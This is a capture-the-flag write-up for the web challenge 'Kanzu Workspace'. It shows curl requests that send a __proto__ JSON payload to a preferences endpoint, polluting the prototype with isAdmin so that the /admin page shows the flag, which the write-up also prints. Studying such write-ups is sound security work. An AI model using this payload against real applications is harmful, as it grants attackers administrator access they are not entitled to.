---
title: "Kanzu Workspace"
ctf: "T3rmin4tors CTF 2026"
date: 2026-12-04
category: web
difficulty: easy
points: 150
flag_format: "t3rm26{...}"
author: "novacreme"
---

# Kanzu Workspace

Kanzu is an Express team-workspace app at `http://51.21.161.249:3007/`. Its preferences endpoint deep-merges the JSON request body into a session object, so supplying a `__proto__` key pollutes the object prototype with `isAdmin: true`. The `/admin` route trusts that inherited flag instead of checking the real account role.

## Looking around

The landing page didn't have much beyond the usual app shell. The only interesting routes were:

- `PATCH /api/preferences` — saves `theme` and `density`
- `GET /admin` — returns `403 — Administrators only` for a normal member

A normal preference update comes back with the merged object:

```bash
curl -s -b kj.txt -X PATCH http://51.21.161.249:3007/api/preferences \
  -H 'Content-Type: application/json' \
  -d '{"theme":"dark","density":"compact"}'
```

```json
{"ok":true,"prefs":{"theme":"dark","density":"compact"}}
```

The response echoes the merged preferences, which is a strong hint that the body is being merged rather than validated field by field.

## Prototype pollution

Instead of a normal preference, I sent a `__proto__` object:

```bash
curl -s -b kj.txt -X PATCH http://51.21.161.249:3007/api/preferences \
  -H 'Content-Type: application/json' \
  -d '{"__proto__":{"isAdmin":true}}'
```

```json
{"ok":true,"prefs":{"theme":"light","density":"comfortable"}}
```

The merge assigns to `prefs.__proto__`, so the polluted `isAdmin` becomes inherited by every object that shares that prototype. I also tried `constructor.prototype`, a top-level `isAdmin`, and `role`; none of those worked, because the app only merges one level deep.

## Opening the admin console

With the polluted session, the admin guard now sees `isAdmin` as truthy:

```bash
curl -s -b kj.txt http://51.21.161.249:3007/admin
```

```html
<h2>Workspace administration</h2>
<p>Master workspace key:</p>
<code>{pr0t0typ3_p0llut10n_m4k3s_3v3ry0n3_4dm1n}</code>
```

The page returns the braced body without the event prefix, so the submission flag is `t3rm26` + that value.

## What I took from it

- The echoed, merged preferences were the hint to try a shape the validator wouldn't expect.
- `constructor.prototype` and a top-level `isAdmin` didn't work; only the one-level `__proto__` merge did.

## Flag

```text
t3rm26{pr0t0typ3_p0llut10n_m4k3s_3v3ry0n3_4dm1n}
```
